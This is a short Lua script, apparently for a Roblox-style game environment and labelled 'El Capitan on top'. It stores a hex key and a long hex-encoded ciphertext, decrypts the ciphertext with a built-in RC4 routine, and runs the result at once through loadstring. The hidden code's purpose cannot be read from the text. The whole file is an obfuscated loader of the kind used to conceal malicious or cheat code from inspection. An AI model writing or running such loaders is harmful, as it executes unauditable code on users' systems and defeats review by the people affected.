--[[ ⚓ El Capitan on top ]]
local k="0f9364d5eff43e909b2686c83c5488eea3fb5cc42c3b651c3fda7185ce4864a6"
local d="59c17d65c0963a3ab5a1bf322045852f612cb4f98d5ce3f9cc05bcc44c743c31cadf32ed92ca97ed3cded6197d3d72e3e49f97d4e99370d7fe6549e89177094f20b0524b6b783e631f054f82bf6386d749ee37af65bce2e0913fd064f351ce4b5d4436c1c494aa82a452b08a878f0bf92828ff06fe756cd8d31e7a449f0a8737e672444cee416c32e7acf4897fbfa3f0538c1683ba265c54a19dc879babc3a7b2682e2bcf0ebe4e8cb1b4572b95570f2aa901c66b606dad77e5bd91001bdc152fb3bc28e473f8ea55434225777d8f2675b44b88cbbbdb2b312f05cdb87bb7775558c429720d466d0a42b9e7afbf6b5e63b0cc8d68b60bed929136986292c2c50a056fa0c3cf7c3561845c398311e9f3ddba5f75b33e17ab20309a91c0362fa1abd9a43cb2888cc9997e97eaa4a4ab0c0a77af3c6a56960131e4fae1cbbb4df93ec5430b002394f75b9cecbdec0be30e52d3052e9de4610fafca7d830adf0c725d9a9508530c5964f53a3d2de62e58bbe20e861aaa17f7b741dca31d2f3e8e39c7df0893766c7fd93620d700af837d070c41003d7257b69c45723751fa1e0f96c4bce4ed6f35af1a5f1f5044d2667ca54537cd0a2d97d621eb67d4ba79a5019ff5e6c63016f91fb07380583e3f2e11ac918911d29d1da263fa5ab15081213b97e9c5e81005998df6eedc6cc982a6d3a974da2b754abdd146442cd0c79aefd1080a05acfd6d8a67b3db21f70950c1813b066cd6b1b02ef1222d0d04aa3313d39a86a9a332a82abca25515d43e621fbb3f8f26133153a49d7f5b84fb879c3713c4e5f7fc5f428b03553abb2373c111afee4ecd89422db0e45f68cca069a599feca1a7114f71ed50e19d76ad"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
